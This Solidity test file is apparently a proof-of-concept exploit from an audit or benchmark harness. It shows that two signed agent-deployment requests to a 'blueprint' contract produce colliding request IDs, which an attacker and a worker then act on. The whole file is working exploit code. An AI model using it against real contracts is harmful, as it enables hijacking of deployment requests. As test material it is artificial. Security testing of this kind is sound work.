// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L09_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    address private constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function _signDeployment(bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);
        _impact("cond_admin_action", 1);

        address signer = vm.addr(PK);
        address attacker = address(0xBEEF);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        bytes32 pid = bytes32(0);
        string memory prop = "proposal";
        string memory url1 = "url1";
        string memory url2 = "url2";

        bytes memory sig1 = _signDeployment(pid, prop, url1);
        bytes memory sig2 = _signDeployment(pid, prop, url2);

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithSigWithNFT(pid, prop, WORKER, url1, sig1, 1);
        bytes32 req2 = blueprint.createAgentWithSigWithNFT(pid, prop, WORKER, url2, sig2, 2);
        vm.stopPrank();

        assertEq(req1, req2, "request IDs should collide");

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(pid, req1, "proof");
    }
}
